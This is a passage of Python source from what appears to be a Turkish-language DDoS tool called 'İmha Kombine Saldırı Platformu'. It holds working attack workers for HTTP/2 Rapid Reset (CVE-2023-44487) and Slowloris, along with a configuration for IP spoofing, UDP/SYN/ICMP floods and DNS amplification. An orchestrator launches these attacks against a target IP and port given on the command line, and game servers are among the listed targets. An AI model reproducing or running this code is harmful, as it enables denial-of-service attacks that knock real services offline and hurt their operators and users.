                # Adaptive rate limiting
                time.sleep(random.uniform(0.0001, 0.001))
                
            except Exception as e:
                time.sleep(0.01)

# ═══════════════════════════════════════════════════════════════
# HTTP/2 RAPID RESET - FULL IMPLEMENTATION
# ═══════════════════════════════════════════════════════════════

class HTTP2RapidResetWorker:
    """
    Tam HTTP/2 Rapid Reset implementasyonu (CVE-2023-44487).
    Her bağlantıda 100 stream, hepsi RST_STREAM ile sıfırlanır.
    TLS 1.3 ALPN ile h2 negotiation, gerçekçi fingerprint.
    """
    
    # TLS cipher suite'leri - gerçek tarayıcı profili
    CIPHERS = (
        'ECDHE+AESGCM:ECDHE+CHACHA20:DHE+AESGCM:DHE+CHACHA20:'
        'ECDHE+AES256+SHA384:ECDHE+AES128+SHA256:'
        'ECDHE+AES256+SHA:ECDHE+AES128+SHA:'
        'AES256-GCM-SHA384:AES128-GCM-SHA256:'
        'AES256-SHA256:AES128-SHA256'
    )
    
    def __init__(self, config: 'WarConfig'):
        self.config = config
        self.running = False
        self.stats = {"connections": 0, "streams": 0, "resets": 0, "bytes": 0}
        self.ssl_ctx = None
        self._init_ssl()
    
    def _init_ssl(self):
        """TLS context - browser-like fingerprint"""
        try:
            self.ssl_ctx = ssl_module.create_default_context()
            self.ssl_ctx.check_hostname = False
            self.ssl_ctx.verify_mode = ssl_module.CERT_NONE
            self.ssl_ctx.set_alpn_protocols(['h2', 'http/1.1'])
            self.ssl_ctx.set_ciphers(self.CIPHERS)
            self.ssl_ctx.options |= ssl_module.OP_NO_TICKET
        except Exception:
            self.ssl_ctx = None
    
    def _create_h2_connection(self) -> h2.connection.H2Connection:
        """H2 bağlantısı oluştur, agresif ayarlar"""
        h2_config = h2.config.H2Configuration(
            client_side=True,
            header_encoding='utf-8',
            validate_outbound_headers=False,
            validate_inbound_headers=False
        )
        conn = h2.connection.H2Connection(config=h2_config)
        
        # Custom settings: MAX_CONCURRENT_STREAMS bypass
        conn.update_settings({
            SettingCodes.MAX_CONCURRENT_STREAMS: 65535,
            SettingCodes.INITIAL_WINDOW_SIZE: 2147483647,
            SettingCodes.MAX_FRAME_SIZE: 16777215,
            SettingCodes.MAX_HEADER_LIST_SIZE: 2147483647,
        })
        
        return conn
    
    def _build_request_headers(self, stream_id: int) -> List[Tuple[str, str]]:
        """Gerçekçi request header'ları"""
        paths = ['/', '/api', '/login', '/register', '/search', '/index.html', 
                 '/wp-admin', '/.env', '/config', '/health']
        
        return [
            (':method', random.choice(['GET', 'POST', 'HEAD'])),
            (':path', random.choice(paths) + '?' + str(random.randint(0, 99999))),
            (':scheme', 'https'),
            (':authority', self.config.target_ip),
            ('user-agent', _UA.random()),
            ('accept', '*/*'),
            ('accept-language', 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7'),
            ('accept-encoding', 'gzip, deflate, br'),
            ('cache-control', 'no-cache'),
            ('pragma', 'no-cache'),
            ('sec-fetch-dest', 'empty'),
            ('sec-fetch-mode', 'cors'),
            ('sec-fetch-site', 'cross-site'),
            ('x-request-id', hashlib.md5(str(random.random()).encode()).hexdigest()),
        ]
    
    async def run(self):
        """Ana Rapid Reset döngüsü"""
        self.running = True
        
        target_ip = self.config.target_ip
        target_port = self.config.target_port or 443
        
        while self.running:
            sock = None
            ssock = None
            
            try:
                # Raw socket
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(3)
                
                # TLS handshake
                if self.ssl_ctx:
                    ssock = self.ssl_ctx.wrap_socket(sock, server_hostname=target_ip)
                    ssock.connect((target_ip, target_port))
                else:
                    sock.connect((target_ip, target_port))
                    ssock = sock
                
                # H2 bağlantısı
                h2_conn = self._create_h2_connection()
                h2_conn.initiate_connection()
                ssock.sendall(h2_conn.data_to_send())
                
                self.stats["connections"] += 1
                self.stats["bytes"] += len(h2_conn.data_to_send())
                
                # Stream açma ve reset'leme döngüsü
                streams_per_conn = min(100, self.config.burst_size)
                
                for i in range(streams_per_conn):
                    if not self.running:
                        break
                    
                    try:
                        headers = self._build_request_headers(i)
                        stream_id = h2_conn.get_next_available_stream_id()
                        
                        if stream_id > 0x7FFFFFFF:
                            break
                        
                        h2_conn.send_headers(stream_id, headers, end_stream=True)
                        ssock.sendall(h2_conn.data_to_send())
                        self.stats["streams"] += 1
                        self.stats["bytes"] += len(h2_conn.data_to_send())
                        
                        # Hemen RST_STREAM
                        h2_conn.reset_stream(stream_id)
                        ssock.sendall(h2_conn.data_to_send())
                        self.stats["resets"] += 1
                        self.stats["bytes"] += len(h2_conn.data_to_send())
                        
                    except Exception:
                        break
                
                try:
                    ssock.close()
                except:
                    pass
                
                await asyncio.sleep(random.uniform(0.001, 0.01))
                
            except (socket.timeout, ConnectionRefusedError, OSError, ssl_module.SSLError):
                self.stats["connections"] += 1  # Hata da olsa deneme sayısı
                try:
                    if ssock:
                        ssock.close()
                    elif sock:
                        sock.close()
                except:
                    pass
                await asyncio.sleep(0.05)
            
            except Exception as e:
                await asyncio.sleep(0.1)

# ═══════════════════════════════════════════════════════════════
# SLOWLORIS - REWRITTEN WITH CONNECTION POOL
# ═══════════════════════════════════════════════════════════════

class SlowlorisWorker:
    """Bağlantı havuzunu tüketen persistent Slowloris"""
    
    def __init__(self, config: 'WarConfig'):
        self.config = config
        self.running = False
        self.stats = {"connections": 0, "active": 0}
        self._active_sockets: List[socket.socket] = []
        self._lock = threading.Lock()
    
    async def run(self):
        """Slowloris ana döngüsü"""
        self.running = True
        
        target_ip = self.config.target_ip
        target_port = self.config.target_port or 80
        
        while self.running:
            try:
                # Yeni bağlantı
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(30)
                sock.connect((target_ip, target_port))
                
                # Eksik request gönder - asla tamamlama
                partial_request = (
                    f"GET /{random.randint(0, 99999)} HTTP/1.1\r\n"
                    f"Host: {target_ip}\r\n"
                    f"User-Agent: {_UA.random()}\r\n"
                    f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                    f"Accept-Language: tr-TR,tr;q=0.9,en;q=0.8\r\n"
                    f"Accept-Encoding: gzip, deflate\r\n"
                    f"Connection: keep-alive\r\n"
                )
                sock.send(partial_request.encode())
                
                with self._lock:
                    self._active_sockets.append(sock)
                    self._active.append(sock)
                    self.stats["connections"] += 1
                    self.stats["active"] = len(self._active_sockets)
                
                # Periyodik header göndererek bağlantıyı canlı tut
                for _ in range(random.randint(5, 20)):
                    if not self.running:
                        break
                    try:
                        keep_alive_header = (
                            f"X-KeepAlive-{random.randint(0, 999999)}: "
                            f"{hashlib.md5(str(random.random()).encode()).hexdigest()}\r\n"
                        )
                        sock.send(keep_alive_header.encode())
                        await asyncio.sleep(random.uniform(3, 10))
                    except:
                        break
                
            except (socket.timeout, ConnectionRefusedError, OSError):
                # Havuz dolduğunda yeni bağlantı açılamaz - bu başarıdır
                await asyncio.sleep(1)
            
            except Exception:
                await asyncio.sleep(0.5)
            
            finally:
                # Ölü bağlantıları temizle
                self._cleanup_dead()
    
    def _cleanup_dead(self):
        """Ölü socket'leri temizle"""
        with self._lock:
            alive = []
            for sock in self._active_sockets:
                try:
                    # Socket hala açık mı kontrol et
                    _, writable, _ = select.select([], [sock], [], 0)
                    if writable:
                        alive.append(sock)
                    else:
                        sock.close()
                except:
                    try:
                        sock.close()
                    except:
                        pass
            
            self._active_sockets = alive
            self.stats["active"] = len(self._active_sockets)

# ═══════════════════════════════════════════════════════════════
# KONFİGÜRASYON SINIFI - COMPLETE
# ═══════════════════════════════════════════════════════════════

@dataclass
class WarConfig:
    """Tam konfigürasyon"""
    target_ip: str = ""
    target_port: int = 0
    target_protocol: str = "generic"
    
    # IP Spoofing
    spoof_mode: str = "random_global"  # random_global, private, global, veya subnet adresi
    spoof_subnet: Optional[str] = None
    
    # Performance
    max_threads: int = 200
    packet_size_min: int = 64
    packet_size_max: int = 1400
    burst_size: int = 20
    
    # Features
    enable_l4_udp: bool = True
    enable_l4_tcp_syn: bool = True
    enable_l4_icmp: bool = True
    enable_l4_teardrop: bool = True
    enable_l7_http2: bool = True
    enable_l7_slowloris: bool = True
    enable_l7_xmlrpc: bool = True
    enable_reflection: bool = True
    enable_game_hex: bool = True
    
    # Evasion
    randomize_packet_size: bool = True
    randomize_ttl: bool = True
    randomize_tos: bool = True
    fragment_packets: bool = False
    
    # Reflection
    enable_dns_amp: bool = True
    enable_ntp_amp: bool = False
    enable_memcached_amp: bool = False

# ═══════════════════════════════════════════════════════════════
# SALDIRI ORKESTRATÖRÜ
# ═══════════════════════════════════════════════════════════════

class ImhaOrchestrator:
    """Tüm saldırı vektörlerini orkestre eden ana sınıf"""
    
    def __init__(self, config: WarConfig):
        self.config = config
        self.ip_range = SmartIPRange(config.spoof_mode, config.spoof_subnet)
        self.raw_mgr = RawSocketManager()
        
        # Engine'ler
        self.udp_workers: List[UDPFloodWorker] = []
        self.http2_workers: List[HTTP2RapidResetWorker] = []
        self.slowloris_workers: List[SlowlorisWorker] = []
        self.reflection_amp: Optional[ReflectionAmplifier] = None
        
        # İstatistik
        self.start_time = time.time()
        self._running = False
        self._threads: List[threading.Thread] = []
        self._async_tasks: List[asyncio.Task] = []
    
    def _print_banner(self):
        """ASCII banner"""
        print(f"""
{Fore.RED}╔══════════════════════════════════════════════════════════════╗
{Fore.RED}║  İMHA KOMBİNE SALDIRI PLATFORMU v2.0 - PRODUCTION GRADE      ║
{Fore.WHITE}║  L4: UDP/SYN/ICMP/Teardrop + DNS/NTP Reflection              ║
{Fore.WHITE}║  L7: HTTP/2 Rapid Reset + Slowloris + XML-RPC                 ║
{Fore.YELLOW}║  HEX: Minecraft | CS 1.6 | FiveM | TeamSpeak3                 ║
{Fore.CYAN}║  Mimar: Siyuş Başkan | İmhaTeam.org                           ║
{Fore.RED}╚══════════════════════════════════════════════════════════════╝
""")
    
    def start(self, duration: int = 0):
        """Tüm saldırıları başlat"""
        self._running = True
        self._print_banner()
        
        print(f"{Fore.GREEN}[+] Hedef: {self.config.target_ip}:{self.config.target_port}")
        print(f"{Fore.GREEN}[+] Protokol: {self.config.target_protocol}")
        print(f"{Fore.GREEN}[+] Spoof Mode: {self.config.spoof_mode}")
        print(f"{Fore.GREEN}[+] Raw Socket: {'AKTİF' if self.raw_mgr.has_raw else 'FALLBACK'}")
        
        # Layer 4 UDP Flood
        if self.config.enable_l4_udp:
            l4_threads = min(self.config.max_threads // 2, 100)
            for i in range(l4_threads):
                worker = UDPFloodWorker(self.config, self.ip_range, self.raw_mgr)
                self.udp_workers.append(worker)
                t = threading.Thread(target=worker.run, daemon=True)
                t.start()
                self._threads.append(t)
            print(f"{Fore.GREEN}[+] L4 UDP: {l4_threads} thread başlatıldı")
        
        # Reflection Amplification
        if self.config.enable_reflection and self.config.enable_dns_amp:
            self.reflection_amp = ReflectionAmplifier(self.config.target_ip)
            for i in range(10):
                t = threading.Thread(
                    target=lambda: asyncio.run(self.reflection_amp.reflection_worker("dns")),
                    daemon=True
                )
                t.start()
                self._threads.append(t)
            print(f"{Fore.GREEN}[+] DNS Reflection: 10 thread başlatıldı")
        
        # Layer 7 HTTP/2 Rapid Reset
        if self.config.enable_l7_http2 and _DEPS.get('h2'):
            l7_threads = min(self.config.max_threads // 4, 50)
            for i in range(l7_threads):
                worker = HTTP2RapidResetWorker(self.config)
                self.http2_workers.append(worker)
            
            async def run_http2_workers():
                tasks = [w.run() for w in self.http2_workers]
                self._async_tasks = [asyncio.ensure_future(t) for t in tasks]
                await asyncio.gather(*self._async_tasks, return_exceptions=True)
            
            t = threading.Thread(target=lambda: asyncio.run(run_http2_workers()), daemon=True)
            t.start()
            self._threads.append(t)
            print(f"{Fore.GREEN}[+] L7 HTTP/2: {l7_threads} worker başlatıldı")
        
        # Slowloris
        if self.config.enable_l7_slowloris:
            for i in range(20):
                worker = SlowlorisWorker(self.config)
                self.slowloris_workers.append(worker)
                t = threading.Thread(target=lambda w=worker: asyncio.run(w.run()), daemon=True)
                t.start()
                self._threads.append(t)
            print(f"{Fore.GREEN}[+] L7 Slowloris: 20 worker başlatıldı")
        
        # Game Hex gösterimi
        if self.config.enable_game_hex and self.config.target_protocol != "generic":
            hex_count = len(GameHexDB.get_hexes(self.config.target_protocol))
            print(f"{Fore.YELLOW}[+] Oyun HEX: {hex_count} özel imza yüklendi")
        
        print(f"\n{Fore.RED}[!] SALDIRI BAŞLADI. Çıkmak için CTRL+C\n")
        
        # Stats döngüsü
        try:
            while self._running:
                time.sleep(2)
                self._print_stats()
                
                if duration > 0 and (time.time() - self.start_time) >= duration:
                    break
        except KeyboardInterrupt:
            pass
        finally:
            self.stop()
    
    def _print_stats(self):
        """Canlı istatistik"""
        elapsed = time.time() - self.start_time
        
        total_udp = sum(w.stats["packets"] for w in self.udp_workers)
        total_h2 = sum(w.stats["resets"] for w in self.http2_workers)
        total_slow = sum(w.stats["connections"] for w in self.slowloris_workers)
        total_refl = self.reflection_amp.stats["sent"] if self.reflection_amp else 0
        
        total = total_udp + total_h2 + total_slow + total_refl
        
        print(f"\033[2J\033[H")
        self._print_banner()
        print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗")
        print(f"{Fore.CYAN}║ {Fore.WHITE}Süre: {elapsed:.0f}s | Toplam Paket: {total:,} {' ' * 24}{Fore.CYAN}║")
        print(f"{Fore.CYAN}╠══════════════════════════════════════════════════════════════╣")
        print(f"{Fore.CYAN}║ {Fore.GREEN}UDP Flood:     {total_udp:>12,} paket{' ' * 28}{Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.MAGENTA}HTTP/2 Reset:  {total_h2:>12,} stream reset{' ' * 22}{Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.BLUE if hasattr(Fore, 'BLUE') else Fore.CYAN}Slowloris:     {total_slow:>12,} bağlantı{' ' * 26}{Fore.CYAN}║")
        print(f"{Fore.CYAN}║ {Fore.YELLOW}DNS Refl.:     {total_refl:>12,} sorgu{' ' * 30}{Fore.CYAN}║")
        print(f"{Fore.CYAN}╚══════════════════════════════════════════════════════════════╝")
        print(f"{Fore.RED}[!] Spoof: {self.config.spoof_mode} | Raw: {'Var' if self.raw_mgr.has_raw else 'Yok'}")
    
    def stop(self):
        """Durdur"""
        self._running = False
        for w in self.udp_workers:
            w.running = False
        for w in self.http2_workers:
            w.running = False
        for w in self.slowloris_workers:
            w.running = False
        
        for task in self._async_tasks:
            task.cancel()
        
        print(f"\n{Fore.YELLOW}[!] Durduruldu.")
        self._print_stats()

# ═══════════════════════════════════════════════════════════════
# CLI
# ═══════════════════════════════════════════════════════════════

if __name__ == "__main__":
    import argparse
    
    # Kaynak limitlerini yükselt
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except:
        pass
    
    parser = argparse.ArgumentParser(
        description="İmha Kombine Saldırı Platformu v2.0",
        epilog="Siyuş Başkan - İmhaTeam.org"
    )
    parser.add_argument("-t", "--target", required=True)
    parser.add_argument("-p", "--port", type=int, required=True)
    parser.add_argument("-P", "--protocol", default="generic",
                       choices=["auto", "minecraft", "cs16", "fivem", "teamspeak3"])
    parser.add_argument("-n", "--threads", type=int, default=200)
    parser.add_argument("-s", "--spoof", default="random_global",
                       choices=["random_global", "private", "global"])
    parser.add_argument("--subnet", help="Belirli subnet (örn: 10.0.0.0/8)")
    parser.add_argument("--burst", type=int, default=20)
    parser.add_argument("-d", "--duration", type=int, default=0)
    parser.add_argument("--no-l7", action="store_true")
    parser.add_argument("--no-reflection", action="store_true")
    parser.add_argument("--no-hex", action="store_true")
    
    args = parser.parse_args()
    
    config = WarConfig(
        target_ip=args.target,
        target_port=args.port,
        target_protocol=args.protocol,
        spoof_mode=args.spoof,
        spoof_subnet=args.subnet,
        max_threads=args.threads,
        burst_size=args.burst,
        enable_l7_http2=not args.no_l7,
        enable_l7_slowloris=not args.no_l7,
        enable_reflection=not args.no_reflection,
        enable_game_hex=not args.no_hex,
    )
    
    orch = ImhaOrchestrator(config)
    orch.start(args.duration)
